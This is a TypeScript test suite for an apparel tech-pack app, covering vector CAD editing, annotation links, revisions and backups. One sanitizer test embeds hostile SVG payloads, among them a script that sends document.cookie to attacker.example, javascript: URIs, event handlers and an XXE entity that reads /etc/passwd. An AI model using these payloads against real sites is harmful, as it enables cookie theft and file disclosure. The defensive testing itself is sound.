import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import test from 'node:test';
import {
  createUserTraceableNumber,
  migrateProjectSchema,
  ProductCategoryId,
} from '../domain/schemas';
import { validateTechPackProject } from '../domain/validationEngine';
import { sanitizeSvgContent } from '../server/assetStorageService';
import { EphemeralFilesystemR2Driver } from '../server/cloudStorageAbstraction';
import { devBackupRecoveryService, DevelopmentBackupRecoveryService } from '../server/devBackupService';
import { AccountSessionService } from '../server/securityService';
import { SqliteTechPackStore } from '../server/sqliteRepository';
import { SubmissionWorkflowService } from '../server/submissionWorkflowService';
import { DEV_FIXTURE_IDENTITIES } from '../services/authService';
import { backupRestoreService } from '../services/backupService';
import {
  compileDrawingToSvg,
  DrawingHistoryStack,
  drawingDocumentService,
  ensureHydratedDrawingDoc,
  GARMENT_COMPONENT_LIBRARY,
  inspectProjectDrawingLinks,
  readVectorCraftWasmDrawing,
  resolveBrokenDrawingLink,
  syncDrawingDocToVectorCraftWasm,
  vectorCadOperations,
  VectorCraftWasmGlobal,
} from '../services/drawingAdapter';
import {
  addDrawingView,
  deleteDrawingView,
  MAX_DRAWING_TITLE_LENGTH,
  renameDrawingView,
} from '../ui/editor/drawings/drawingChanges';

const alphaActor = DEV_FIXTURE_IDENTITIES.customer_alpha;
const staffActor = DEV_FIXTURE_IDENTITIES.run_staff;

test('Milestone 4.1: Functional 2D Vector CAD Operations, Bézier Nodes, Symmetry, Grouping, Layers & Undo/Redo', () => {
  const baseDoc = drawingDocumentService.createBlankDrawing(
    'front',
    'RUN-M4-CAD — Front Technical Flat',
    'training_apparel'
  );

  assert.equal(baseDoc.layers.length, 4);
  assert.ok(baseDoc.vectorObjects.length >= 3, 'Category template creates editable vector objects');
  assert.ok(baseDoc.svgPayload.includes('<svg'), 'Compiled SVG payload generated');

  const history = new DrawingHistoryStack(25);

  // 1. Add Rectangle, Ellipse, Line, Polygon, and Cubic Bézier Path
  history.recordBeforeMutation(baseDoc);
  let doc = vectorCadOperations.addVectorShape(baseDoc, {
    kind: 'rect',
    name: 'Chest Bonded Pocket',
    layerId: 'lyr_trims',
    x: 420,
    y: 180,
    width: 80,
    height: 110,
    radius: 4,
    seamStyle: 'single_needle_topstitch',
    fillColor: '#FFFFFF',
  });
  const rectId = doc.vectorObjects[doc.vectorObjects.length - 1].id;

  history.recordBeforeMutation(doc);
  doc = vectorCadOperations.addVectorShape(doc, {
    kind: 'bezier_path',
    name: 'Ergonomic Side Panel Seam',
    layerId: 'lyr_seams',
    x: 360,
    y: 200,
    width: 60,
    height: 240,
    closed: false,
    seamStyle: 'flatlock_seam',
    points: [
      { id: 'pt_a', x: 380, y: 200, pointType: 'corner' },
      {
        id: 'pt_b',
        x: 410,
        y: 320,
        handleInX: 395,
        handleInY: 260,
        handleOutX: 425,
        handleOutY: 380,
        pointType: 'smooth',
      },
      { id: 'pt_c', x: 375, y: 440, pointType: 'corner' },
    ],
  });
  const bezierId = doc.vectorObjects[doc.vectorObjects.length - 1].id;

  // 2. Edit Bézier Anchor Point & Control Handles
  history.recordBeforeMutation(doc);
  doc = vectorCadOperations.updateAnchorPoint(doc, bezierId, 'pt_b', {
    x: 422,
    y: 325,
    handleInX: 400,
    handleInY: 265,
  });
  const updatedBezier = doc.vectorObjects.find((o) => o.id === bezierId)!;
  assert.equal(updatedBezier.points[1].x, 422);
  assert.equal(updatedBezier.points[1].handleInX, 400);
  assert.ok(doc.svgPayload.includes('C 422 325') || doc.svgPayload.includes('400 265'));

  // 3. Insert Garment Component Preset
  history.recordBeforeMutation(doc);
  doc = vectorCadOperations.insertComponentPreset(doc, 'pocket_kangaroo', 390, 360);
  assert.ok(
    doc.vectorObjects.some((o) => o.componentKey === 'pocket_kangaroo'),
    'Kangaroo pocket component inserted'
  );

  // 4. Mirror Across Garment Centerline (Symmetry)
  const beforeMirrorCount = doc.vectorObjects.length;
  history.recordBeforeMutation(doc);
  doc = vectorCadOperations.mirrorAcrossCenterline(doc, [rectId]);
  assert.equal(doc.vectorObjects.length, beforeMirrorCount + 1);
  const mirroredRect = doc.vectorObjects[doc.vectorObjects.length - 1];
  // Original x=420, width=80 -> right edge=500 -> mirrored across x=500 -> x = 1000 - 500 = 500
  assert.equal(mirroredRect.x, 500);
  assert.equal(mirroredRect.flipX, true);

  // 5. Align, Group & Ungroup Objects
  history.recordBeforeMutation(doc);
  doc = vectorCadOperations.alignObjects(doc, [rectId, mirroredRect.id], 'top');
  const grouped = vectorCadOperations.groupObjects(
    doc,
    [rectId, mirroredRect.id],
    'Symmetrical Chest Pockets'
  );
  doc = grouped.doc;
  assert.ok(doc.vectorObjects.some((o) => o.id === grouped.groupId && o.kind === 'group'));

  doc = vectorCadOperations.ungroupObjects(doc, grouped.groupId);
  assert.ok(!doc.vectorObjects.some((o) => o.id === grouped.groupId));

  // 6. Duplicate & Delete Objects
  const dupRes = vectorCadOperations.duplicateObjects(doc, [rectId], 15);
  assert.equal(dupRes.duplicatedIds.length, 1);
  doc = vectorCadOperations.deleteObjects(dupRes.doc, dupRes.duplicatedIds);
  assert.ok(!doc.vectorObjects.some((o) => o.id === dupRes.duplicatedIds[0]));

  // 7. Multi-Step Undo & Redo Verification
  assert.equal(history.canUndo, true);
  const undone1 = history.undo(doc);
  assert.ok(undone1);
  assert.equal(history.canRedo, true);
  const redone1 = history.redo(undone1!);
  assert.ok(redone1);
  assert.equal(redone1!.vectorObjects.length, doc.vectorObjects.length);
});

test('Milestone 4.2: Bidirectional POM/BOM/Construction Linking, Visual vs Spec Dimension Separation & Broken-Link Resolution', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-link-'));
  const store = new SqliteTechPackStore(path.join(tmpDir, 'm4_link.sqlite'));

  let project = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-202',
    styleName: 'Pro Velocity Half-Tight',
    categoryId: 'shorts_trousers_leggings',
  });
  fs.rmSync(tmpDir, { recursive: true, force: true });

  // Populate an authoritative user-verified base measurement on POM 0
  const verifiedPom0 = {
    ...project.pointsOfMeasure[0],
    baseSizeValue: createUserTraceableNumber(38.5, alphaActor.userId),
  };
  project = {
    ...project,
    pointsOfMeasure: [verifiedPom0, ...project.pointsOfMeasure.slice(1)],
  };

  const frontDrw = ensureHydratedDrawingDoc(project.drawings[0], project.style.categoryId);
  const pom0 = project.pointsOfMeasure[0];
  const bom0 = project.bomEntries[0];
  const con0 = project.constructionSpecs[0];

  const originalPomBaseValue = pom0.baseSizeValue.value;
  assert.equal(originalPomBaseValue, 38.5);

  // 1. Add linked POM, BOM, and Construction annotations
  let updatedDrw = drawingDocumentService.addOrUpdateAnnotation(frontDrw, {
    id: 'ann_pom_waist',
    viewType: 'front',
    label: 'Waistband Top Width',
    annotationKind: 'callout_pom',
    leaderStyle: 'double_dimension_arrow',
    anchorX: 360,
    anchorY: 100,
    targetX: 640,
    targetY: 100,
    linkedPomId: pom0.id,
    notes: '',
  });
  updatedDrw = drawingDocumentService.addOrUpdateAnnotation(updatedDrw, {
    id: 'ann_bom_shell',
    viewType: 'front',
    label: 'Main Compression Interlock Shell',
    annotationKind: 'callout_bom',
    leaderStyle: 'elbow_arrow',
    anchorX: 480,
    anchorY: 260,
    targetX: 560,
    targetY: 210,
    linkedBomId: bom0.id,
    notes: '',
  });
  updatedDrw = drawingDocumentService.addOrUpdateAnnotation(updatedDrw, {
    id: 'ann_con_flatlock',
    viewType: 'front',
    label: 'Inseam ISO 607 Flatlock',
    annotationKind: 'callout_construction',
    leaderStyle: 'elbow_arrow',
    anchorX: 500,
    anchorY: 310,
    targetX: 580,
    targetY: 340,
    linkedConstructionId: con0.id,
    notes: '',
  });

  project = {
    ...project,
    drawings: [updatedDrw, ...project.drawings.slice(1)],
  };

  // Sync bidirectional POM backlinks
  project = resolveBrokenDrawingLink(project, frontDrw.id, '', {
    action: 'sync_bidirectional_backlinks',
  });

  assert.ok(
    project.pointsOfMeasure[0].linkedDrawingAnnotationIds.includes('ann_pom_waist'),
    'POM backlink synchronized bidirectionally'
  );

  // 2. Verify Visual Canvas Distance vs Authoritative Manufacturing POM Value
  const waistAnn = project.drawings[0].annotations.find((a) => a.id === 'ann_pom_waist')!;
  assert.equal(waistAnn.visualCanvasDistancePx, 280); // 640 - 360 = 280 px on canvas
  assert.equal(
    project.pointsOfMeasure[0].baseSizeValue.value,
    originalPomBaseValue,
    'Graphical annotation distance NEVER overwrites authoritative POM specification value'
  );

  // Scale all vector objects on canvas and confirm POM base value remains untouched
  const scaledDrw = vectorCadOperations.transformObjects(
    project.drawings[0],
    project.drawings[0].vectorObjects.map((o) => o.id),
    { scaleFactorX: 1.5, scaleFactorY: 1.5 }
  );
  project = {
    ...project,
    drawings: [scaledDrw, ...project.drawings.slice(1)],
  };
  assert.equal(
    project.pointsOfMeasure[0].baseSizeValue.value,
    originalPomBaseValue,
    'Scaling vector geometry NEVER mutates POM measurements'
  );

  // 3. Simulate deleting the linked POM, BOM item, and Construction spec -> verify Broken-Link Detection
  const brokenProject = {
    ...project,
    pointsOfMeasure: project.pointsOfMeasure.slice(1), // delete pom0
    bomEntries: [], // delete bom0
    constructionSpecs: [], // delete con0
  };

  const issues = inspectProjectDrawingLinks(brokenProject);
  assert.ok(issues.some((i) => i.kind === 'orphaned_pom_link' && i.annotationId === 'ann_pom_waist'));
  assert.ok(issues.some((i) => i.kind === 'orphaned_bom_link' && i.annotationId === 'ann_bom_shell'));
  assert.ok(
    issues.some((i) => i.kind === 'orphaned_construction_link' && i.annotationId === 'ann_con_flatlock')
  );

  const valReport = validateTechPackProject(brokenProject);
  assert.equal(valReport.overallStatus, 'incomplete_critical');
  assert.ok(
    valReport.findings.some((f) => f.section === 'drawings' && f.severity === 'error'),
    'Validation engine flags orphaned drawing links as critical errors'
  );

  // 4. Resolve broken links explicitly without silent reassignment (testing relink_pom, convert_to_unlinked_note, and delete_annotation)
  const remainingPom = brokenProject.pointsOfMeasure[0];
  let resolvedProject = resolveBrokenDrawingLink(
    brokenProject,
    frontDrw.id,
    'ann_pom_waist',
    { action: 'relink_pom', targetPomId: remainingPom.id }
  );
  resolvedProject = resolveBrokenDrawingLink(
    resolvedProject,
    frontDrw.id,
    'ann_front_1',
    { action: 'delete_annotation' }
  );
  resolvedProject = resolveBrokenDrawingLink(
    resolvedProject,
    frontDrw.id,
    'ann_bom_shell',
    { action: 'convert_to_unlinked_note' }
  );
  resolvedProject = resolveBrokenDrawingLink(
    resolvedProject,
    frontDrw.id,
    'ann_con_flatlock',
    { action: 'convert_to_unlinked_note' }
  );

  const remainingIssues = inspectProjectDrawingLinks(resolvedProject);
  assert.equal(
    remainingIssues.filter((i) => i.severity === 'error').length,
    0,
    'All broken link errors resolved cleanly'
  );
  assert.ok(
    resolvedProject.pointsOfMeasure[0].linkedDrawingAnnotationIds.includes('ann_pom_waist'),
    'Relinked POM received backlink'
  );
});

test('Milestone 4.3: Deep SVG Security Sanitizer & Malicious Payload Rejection (Prompt 04 §13)', () => {
  // 1. Strip <script>, inline event handlers, <foreignObject>, javascript: URI, and external http:// leaks
  const maliciousSvg = `<svg xmlns="http://www.w3.org/2000/svg" onload="alert(1)">
    <script>fetch("https://attacker.example/steal?c=" + document.cookie)</script>
    <foreignObject width="100" height="100"><iframe src="javascript:alert(2)"></iframe></foreignObject>
    <a href="javascript:evil()"><text x="10" y="20" onclick="steal()">Click</text></a>
    <image href="https://evil-tracker.example/pixel.png" width="10" height="10"/>
    <style>@import url("https://evil.example/leak.css"); .cls { fill: url(https://evil.example/p); }</style>
    <path d="M 10 10 L 90 90 Z" stroke="#1C1917"/>
  </svg>`;

  const audit = sanitizeSvgContent(maliciousSvg);
  assert.equal(audit.modified, true);
  assert.ok(!audit.sanitizedSvg.includes('<script'));
  assert.ok(!audit.sanitizedSvg.includes('<foreignObject'));
  assert.ok(!audit.sanitizedSvg.includes('<iframe'));
  assert.ok(!audit.sanitizedSvg.includes('onload='));
  assert.ok(!audit.sanitizedSvg.includes('onclick='));
  assert.ok(!audit.sanitizedSvg.includes('javascript:'));
  assert.ok(!audit.sanitizedSvg.includes('https://evil-tracker.example'));
  assert.ok(!audit.sanitizedSvg.includes('@import'));
  assert.ok(audit.sanitizedSvg.includes('<path d="M 10 10 L 90 90 Z"'));
  assert.ok(audit.strippedThreats.includes('script_element'));
  assert.ok(audit.strippedThreats.includes('forbidden_embedded_element'));
  assert.ok(audit.strippedThreats.includes('inline_event_handler'));
  assert.ok(audit.strippedThreats.includes('unsafe_uri_scheme'));
  assert.ok(audit.strippedThreats.includes('external_resource_reference'));

  // 2. Reject XXE / XML ENTITY declarations outright
  const xxeSvg = `<?xml version="1.0"?><!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///etc/passwd"> ]><svg>&xxe;</svg>`;
  assert.throws(
    () => sanitizeSvgContent(xxeSvg),
    /XML DOCTYPE\/ENTITY declarations/
  );

  // 3. Reject excessive node counts
  const manyNodesSvg = `<svg>${'<rect width="1" height="1"/>'.repeat(120)}</svg>`;
  assert.throws(
    () => sanitizeSvgContent(manyNodesSvg, { maxNodes: 50 }),
    /element node count/
  );

  // 4. Reject malformed path syntax
  const badPathSvg = `<svg><path d="M 10 10 L 20 20 <script>evil()</script>"/></svg>`;
  assert.throws(
    () => sanitizeSvgContent(badPathSvg),
    /malformed <path d=/
  );
});

test('Milestone 4.4: Persistence, Revision Restore, Portable Archive Round-Trip, Frozen Submission Snapshots & Non-Destructive Dev Backup', async () => {
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-store-'));
  const dbPath = path.join(tmpDir, 'm4.sqlite');
  const store = new SqliteTechPackStore(dbPath);
  store.seedDevelopmentStarterIfEmpty();

  // 1. Create project and add complex vector drawing edits
  const created = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-305',
    styleName: 'Alpine Storm 3L Shell Jacket',
    categoryId: 'jackets_outerwear',
  });

  let frontDrw = ensureHydratedDrawingDoc(created.drawings[0], 'jackets_outerwear');
  frontDrw = vectorCadOperations.insertComponentPreset(frontDrw, 'placket_quarter_zip', 492, 70);
  frontDrw = vectorCadOperations.insertComponentPreset(frontDrw, 'pocket_zip_welt', 550, 185);
  frontDrw = drawingDocumentService.addOrUpdateAnnotation(frontDrw, {
    id: 'ann_m4_chest',
    viewType: 'front',
    label: 'Chest Width 2.5cm Below Armhole',
    annotationKind: 'callout_pom',
    leaderStyle: 'elbow_arrow',
    anchorX: 350,
    anchorY: 220,
    targetX: 650,
    targetY: 220,
    linkedPomId: created.pointsOfMeasure[0].id,
    notes: '',
  });

  const rev2Project = await store.updateProject(alphaActor, {
    project: {
      ...created,
      drawings: [frontDrw, ...created.drawings.slice(1)],
    },
    saveRevisionSnapshot: true,
    revisionNotes: 'Rev 2.0 with Quarter-Zip Placket, Welt Pocket, and Linked Chest Callout',
  });
  assert.equal(rev2Project.revisionNumber, 2);
  const rev2ObjectCount = rev2Project.drawings[0].vectorObjects.length;
  const rev2AnnotationCount = rev2Project.drawings[0].annotations.length;
  assert.equal(rev2AnnotationCount, 3);

  // 2. Submit immutable snapshot at Revision 2
  const workflowService = new SubmissionWorkflowService(
    store,
    new EphemeralFilesystemR2Driver(path.join(tmpDir, 'r2')),
    new AccountSessionService(store.driver)
  );
  const { submission } = await workflowService.createSubmission(alphaActor, rev2Project.id, {
    customerNotes: 'Submitting Rev 2.0 2D CAD technical flat for factory review.',
    confirmedByUser: true,
    includeSubmissionPdf: false,
  });

  // 3. Mutate the working draft in Revision 3 (delete all vector objects in working draft)
  const mutatedDrw = {
    ...rev2Project.drawings[0],
    vectorObjects: [],
    annotations: [],
  };
  const rev3Project = await store.updateProject(alphaActor, {
    project: {
      ...rev2Project,
      drawings: [mutatedDrw, ...rev2Project.drawings.slice(1)],
    },
    saveRevisionSnapshot: true,
    revisionNotes: 'Rev 3.0 working draft cleared',
  });
  assert.equal(rev3Project.drawings[0].annotations.length, 0);

  // 4. Verify Staff inspecting the submitted snapshot sees the FROZEN Revision 2 drawing state!
  const fetchedSubmission = await store.getSubmissionById(staffActor, submission.id);
  const frozenSnapshotProject = migrateProjectSchema(
    JSON.parse(fetchedSubmission.immutablePayloadJson)
  );
  assert.equal(frozenSnapshotProject.revisionNumber, 2);
  assert.equal(
    frozenSnapshotProject.drawings[0].vectorObjects.length,
    rev2ObjectCount,
    'Submitted snapshot freezes vector objects at submission time'
  );
  assert.equal(
    frozenSnapshotProject.drawings[0].annotations.length,
    rev2AnnotationCount,
    'Submitted snapshot freezes linked annotations at submission time'
  );

  // 5. Restore Revision 2 and verify drawing restoration
  const revisions = await store.listRevisions(alphaActor, rev3Project.id);
  const rev2Record = revisions.find((r) => r.revisionNumber === 2)!;
  const restoredProject = await store.restoreRevision(
    alphaActor,
    rev3Project.id,
    rev2Record.id
  );
  assert.equal(restoredProject.drawings[0].vectorObjects.length, rev2ObjectCount);
  assert.equal(restoredProject.drawings[0].annotations.length, rev2AnnotationCount);

  // 6. Portable Archive Export & Re-Import Round-Trip
  const archive = backupRestoreService.createPortableArchive(
    alphaActor,
    restoredProject,
    revisions
  );
  const verifiedArchive = backupRestoreService.parseAndVerifyArchive(
    JSON.stringify(archive)
  );
  assert.equal(
    verifiedArchive.project.drawings[0].vectorObjects.length,
    rev2ObjectCount,
    'Portable archive preserves full vector scene graph losslessly'
  );

  // 7. Non-Destructive Development Backup & Isolated Restore Verification
  const backupSvc = new DevelopmentBackupRecoveryService(
    dbPath,
    path.join(tmpDir, 'r2'),
    path.join(tmpDir, 'checkpoints')
  );
  const backupOut = backupSvc.createConsistentDevelopmentBackup('unit-test-m4');
  assert.equal(backupOut.manifest.integrityCheck, 'ok');
  assert.equal(backupOut.manifest.securityRedactionPolicy.passwordHashesIncluded, false);
  assert.equal(backupOut.manifest.securityRedactionPolicy.rawSessionTokensIncluded, false);

  const restoreVerify = backupSvc.verifyIsolatedRestore(backupOut.sqliteSnapshotPath);
  assert.equal(restoreVerify.sqliteIntegrityCheck, 'ok');
  assert.equal(restoreVerify.starterProjectPreserved, true);
  assert.equal(restoreVerify.starterProjectOwnerUnchanged, true);

  fs.rmSync(tmpDir, { recursive: true, force: true });
});

test('Milestone 4.5: VectorCraft v0.23.0 WASM Bridge Protocol & 6-Fixture Performance Benchmark Suite (Prompt 04 §15)', async () => {
  const fixtures: Array<{
    name: string;
    categoryId: ProductCategoryId;
    extraComponents: string[];
    stressObjectCount?: number;
  }> = [
    {
      name: '1. Simple T-Shirt Flat (Front + Back)',
      categoryId: 'tshirts_polos',
      extraComponents: ['collar_crew_rib', 'label_neck_woven'],
    },
    {
      name: '2. Technical Training Garment with Seams & Callouts',
      categoryId: 'training_apparel',
      extraComponents: ['placket_quarter_zip', 'seam_raglan_flatlock', 'cuff_rib_thumbhole'],
    },
    {
      name: '3. Multi-Panel Outerwear Jacket with Hardware & Pockets',
      categoryId: 'jackets_outerwear',
      extraComponents: [
        'placket_quarter_zip',
        'pocket_zip_welt',
        'pocket_kangaroo',
        'hardware_drawcord_cordlock',
      ],
    },
    {
      name: '4. Trousers / Leggings with Waistband, Rise & Grading Callouts',
      categoryId: 'shorts_trousers_leggings',
      extraComponents: ['hardware_drawcord_cordlock', 'marker_grainline_vertical'],
    },
    {
      name: '5. Cap / Headwear & Pack Accessory Technical Flat',
      categoryId: 'bags_packs',
      extraComponents: ['hardware_webbing_buckle', 'pocket_zip_welt'],
    },
    {
      name: '6. Stress Fixture (250+ Vector Objects, 50+ Callouts, 20+ Linked POMs)',
      categoryId: 'hoodies_sweatshirts',
      extraComponents: GARMENT_COMPONENT_LIBRARY.map((c) => c.key),
      stressObjectCount: 255,
    },
  ];

  for (const fx of fixtures) {
    const t0 = performance.now();
    let doc = drawingDocumentService.createBlankDrawing(
      'front',
      `${fx.name} — Front Flat`,
      fx.categoryId
    );

    for (const compKey of fx.extraComponents) {
      doc = vectorCadOperations.insertComponentPreset(doc, compKey);
    }

    if (fx.stressObjectCount) {
      const extraObjects = [...doc.vectorObjects];
      for (let i = 0; i < fx.stressObjectCount; i++) {
        extraObjects.push({
          id: `obj_stress_${i}`,
          layerId: i % 2 === 0 ? 'lyr_seams' : 'lyr_trims',
          name: `Stress Stitch Segment #${i + 1}`,
          kind: i % 3 === 0 ? 'bezier_path' : i % 3 === 1 ? 'rect' : 'line',
          x: 220 + (i % 20) * 25,
          y: 90 + Math.floor(i / 20) * 30,
          width: 24,
          height: 18,
          x2: 244 + (i % 20) * 25,
          y2: 108 + Math.floor(i / 20) * 30,
          rotation: 0,
          scaleX: 1,
          scaleY: 1,
          flipX: false,
          flipY: false,
          radius: 2,
          sides: 4,
          points:
            i % 3 === 0
              ? [
                  { id: `sp_${i}_1`, x: 220, y: 100, pointType: 'corner' },
                  {
                    id: `sp_${i}_2`,
                    x: 245,
                    y: 115,
                    handleInX: 230,
                    handleInY: 120,
                    handleOutX: 240,
                    handleOutY: 95,
                    pointType: 'smooth',
                  },
                ]
              : [],
          closed: false,
          strokeColor: '#1C1917',
          strokeWidth: 1.5,
          seamStyle: 'single_needle_topstitch',
          fillColor: 'none',
          opacity: 1,
          visible: true,
          locked: false,
          childIds: [],
        });
      }

      const stressAnnotations = [];
      for (let c = 0; c < 52; c++) {
        stressAnnotations.push({
          id: `ann_stress_${c}`,
          viewType: 'front' as const,
          label: `POM-${String(c + 1).padStart(2, '0')} Spec Point`,
          annotationKind: 'callout_pom' as const,
          badgeNumber: c + 1,
          leaderStyle: 'elbow_arrow' as const,
          anchorX: 300 + (c % 10) * 35,
          anchorY: 120 + Math.floor(c / 10) * 65,
          targetX: 340 + (c % 10) * 35,
          targetY: 95 + Math.floor(c / 10) * 65,
          visualCanvasDistancePx: 47.17,
          linkedPomId: `pom_${(c % 22) + 1}`,
          notes: '',
        });
      }

      doc = ensureHydratedDrawingDoc(
        {
          ...doc,
          vectorObjects: extraObjects,
          annotations: stressAnnotations,
        },
        fx.categoryId
      );
      assert.ok(doc.vectorObjects.length >= 255);
      assert.equal(doc.annotations.length, 52);
    }

    const svgExportStart = performance.now();
    const exportedSvg = compileDrawingToSvg(doc, { includeCalloutOverlays: true });
    const svgExportMs = performance.now() - svgExportStart;
    const totalMs = performance.now() - t0;

    assert.ok(exportedSvg.startsWith('<svg'));
    assert.ok(
      svgExportMs < 150,
      `SVG export for ${fx.name} completed in ${svgExportMs.toFixed(2)}ms (<150ms budget)`
    );
    assert.ok(
      totalMs < 500,
      `Full CAD hydration + compilation for ${fx.name} completed in ${totalMs.toFixed(2)}ms (<500ms budget)`
    );
  }

  // Verify VectorCraft v0.23.0 WASM bridge protocol synchronization
  const executedCommands: Array<{ cmd: string; params?: Record<string, unknown> }> = [];
  let openedName = '';
  let openedSvg = '';
  let opening = true;
  const mockVcWasm: VectorCraftWasmGlobal = {
    async execute(cmd, params) {
      executedCommands.push({ cmd, params });
      if (cmd === 'document.json') {
        if (opening) {
          opening = false;
          throw new Error('no document open');
        }
        return { version: 4, title: openedName, layers: [{ id: 1, name: 'Layer 1' }] };
      }
      if (cmd === 'document.serialize') return { text: openedSvg };
      return { id: executedCommands.length };
    },
    async docInspect() {
      return { layers: [], selection: [] };
    },
    async uiInspect() {
      return { tool: 'selection' };
    },
    async commands() {
      return [];
    },
    openFile(name, bytes) {
      openedName = name;
      openedSvg = new TextDecoder().decode(bytes);
      return true;
    },
    captureDownloads() {},
    files() {
      return [];
    },
    readFile() {
      return new Uint8Array();
    },
  };

  const sampleDoc = drawingDocumentService.createBlankDrawing(
    'front',
    'VC Bridge Sync Test',
    'training_apparel'
  );
  const syncResult = await syncDrawingDocToVectorCraftWasm(mockVcWasm, sampleDoc);
  assert.ok(syncResult.syncedObjectCount >= 3);
  assert.match(openedName, /run-studio-front.*\.svg$/);
  assert.match(syncResult.serializedSvg, /<path[\s>]/);
  assert.ok(executedCommands.some((c) => c.cmd === 'document.json'));
  assert.ok(executedCommands.some((c) => c.cmd === 'document.serialize'));

  // Also verify live /tmp/techpack.sqlite starter project remains 100% intact
  const liveBackupCheck = devBackupRecoveryService.createConsistentDevelopmentBackup(
    'post-milestone4-test-verify'
  );
  const liveRestoreCheck = devBackupRecoveryService.verifyIsolatedRestore(
    liveBackupCheck.sqliteSnapshotPath
  );
  assert.equal(liveRestoreCheck.starterProjectPreserved, true);
  assert.equal(liveRestoreCheck.starterProjectOwnerUnchanged, true);
});

test('Milestone 4.6: VectorCraft Live Read-Back, SVG Preservation Round-Trip, View Controls & Canvas Resize Operations', async () => {
  // 1. readVectorCraftWasmDrawing reads edited SVG + document JSON and rejects invalid SVG
  const editedSvg = '<svg xmlns="http://www.w3.org/2000/svg" viewBox="0 0 1000 620"><path id="vc-edited-seam" d="M 100 100 L 400 220"/></svg>';
  const mockReadApi: Pick<VectorCraftWasmGlobal, 'execute'> = {
    async execute(cmd) {
      if (cmd === 'document.serialize') return { text: editedSvg };
      if (cmd === 'document.json') return { version: 4, title: 'edited-flat.svg', layers: [{ id: 1, name: 'Edited' }] };
      return {};
    },
  };
  const readResult = await readVectorCraftWasmDrawing(mockReadApi);
  assert.equal(readResult.serializedSvg, editedSvg);
  assert.equal(readResult.nativeDocJson.title, 'edited-flat.svg');

  const invalidSvgApi: Pick<VectorCraftWasmGlobal, 'execute'> = {
    async execute(cmd) {
      if (cmd === 'document.serialize') return { text: 'not-an-svg-payload' };
      return {};
    },
  };
  await assert.rejects(() => readVectorCraftWasmDrawing(invalidSvgApi), /valid SVG/);

  // 2. VectorCraft SVG is preserved across ensureHydratedDrawingDoc, exportStandaloneSvg, and syncDrawingDocToVectorCraftWasm
  const baseDoc = drawingDocumentService.createBlankDrawing('front', 'VC Roundtrip Flat', 'training_apparel');
  const savedVcDoc = ensureHydratedDrawingDoc(
    {
      ...baseDoc,
      engineAdapter: 'vectorcraft_wasm_v023',
      svgPayload: editedSvg,
      vectorcraftNativeJson: JSON.stringify(readResult.nativeDocJson),
    },
    'training_apparel'
  );
  assert.equal(savedVcDoc.svgPayload, editedSvg, 'ensureHydratedDrawingDoc preserves saved VectorCraft svgPayload');
  assert.equal(
    drawingDocumentService.exportStandaloneSvg(savedVcDoc),
    editedSvg,
    'exportStandaloneSvg returns preserved VectorCraft SVG'
  );

  let reopenedSvg = '';
  let reopenedName = '';
  const reopenSync = await syncDrawingDocToVectorCraftWasm(
    {
      async execute(cmd) {
        if (cmd === 'document.json') return { title: reopenedName };
        if (cmd === 'document.serialize') return { text: reopenedSvg };
        return {};
      },
      openFile(name, bytes) {
        reopenedName = name;
        reopenedSvg = new TextDecoder().decode(bytes);
        return true;
      },
    },
    savedVcDoc
  );
  assert.equal(reopenedSvg, editedSvg, 'syncDrawingDocToVectorCraftWasm re-sends preserved VectorCraft SVG');
  assert.equal(reopenSync.serializedSvg, editedSvg);

  // 3. View management: side & interior creation, rename (with 120-char clamp), and delete (with next selection & link sync)
  const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), 'run-m4-views-'));
  const store = new SqliteTechPackStore(path.join(tmpDir, 'views.sqlite'));
  let project = await store.createProject(alphaActor, {
    styleCode: 'RUN-M4-VIEWS',
    styleName: 'Five-View Shell',
    categoryId: 'jackets_outerwear',
  });
  fs.rmSync(tmpDir, { recursive: true, force: true });

  const sideRes = addDrawingView(project, 'side');
  project = sideRes.project;
  assert.equal(sideRes.created.viewType, 'side');

  const interiorRes = addDrawingView(project, 'interior');
  project = interiorRes.project;
  assert.equal(interiorRes.created.viewType, 'interior');

  // Rename with >120 chars clamps cleanly; blank title is ignored
  const longTitle = 'A'.repeat(MAX_DRAWING_TITLE_LENGTH + 25);
  project = renameDrawingView(project, sideRes.created.id, `  ${longTitle}  `);
  const renamedSide = project.drawings.find((d) => d.id === sideRes.created.id)!;
  assert.equal(renamedSide.title.length, MAX_DRAWING_TITLE_LENGTH);

  const afterBlankRename = renameDrawingView(project, sideRes.created.id, '   ');
  assert.equal(
    afterBlankRename.drawings.find((d) => d.id === sideRes.created.id)!.title,
    renamedSide.title
  );

  // Delete middle view selects next remaining view; deleting all views yields null
  const delSide = deleteDrawingView(project, sideRes.created.id);
  project = delSide.project;
  assert.ok(!project.drawings.some((d) => d.id === sideRes.created.id));
  assert.equal(delSide.nextSelectedDrawingId, interiorRes.created.id);

  let lastNextId: string | null = delSide.nextSelectedDrawingId;
  for (const d of [...project.drawings]) {
    const res = deleteDrawingView(project, d.id);
    project = res.project;
    lastNextId = res.nextSelectedDrawingId;
  }
  assert.equal(project.drawings.length, 0);
  assert.equal(lastNextId, null);

  // 4. vectorCadOperations.resizeObject: rect, line, bezier_path, min 4px, locked guard
  let cadDoc = vectorCadOperations.addVectorShape(baseDoc, {
    kind: 'rect',
    name: 'Resizable Pocket',
    layerId: 'lyr_trims',
    x: 200,
    y: 150,
    width: 100,
    height: 80,
  });
  const rectId = cadDoc.vectorObjects[cadDoc.vectorObjects.length - 1].id;

  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { x: 180, y: 140, width: 160, height: 120 });
  const resizedRect = cadDoc.vectorObjects.find((o) => o.id === rectId)!;
  assert.equal(resizedRect.x, 180);
  assert.equal(resizedRect.y, 140);
  assert.equal(resizedRect.width, 160);
  assert.equal(resizedRect.height, 120);

  // Minimum 4px enforcement on rect
  cadDoc = vectorCadOperations.resizeObject(cadDoc, rectId, { width: 1, height: 2 });
  const minRect = cadDoc.vectorObjects.find((o) => o.id === rectId)!;
  assert.equal(minRect.width, 4);
  assert.equal(minRect.height, 4);

  // Line endpoint resize and <4px guard
  cadDoc = vectorCadOperations.addVectorShape(cadDoc, {
    kind: 'line',
    name: 'Resizable Seam',
    layerId: 'lyr_seams',
    x: 100,
    y: 200,
    x2: 260,
    y2: 200,
    width: 160,
